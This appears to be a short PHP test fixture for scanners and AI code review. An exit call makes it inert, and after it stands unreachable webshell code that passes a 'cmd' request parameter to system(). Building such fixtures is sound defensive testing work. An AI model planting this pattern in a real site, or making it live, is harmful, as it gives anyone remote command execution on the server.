<?php
/*
 * SHIELD-X AI triage fixture.
 *
 * The exit below makes this sample inert when accessed. The unreachable code is
 * intentionally webshell-shaped so scanner and AI-review workflows can be tested
 * without performing a command or contacting another system.
 */
exit;

$requestedCommand = isset($_REQUEST['cmd']) ? (string) $_REQUEST['cmd'] : '';
system($requestedCommand);
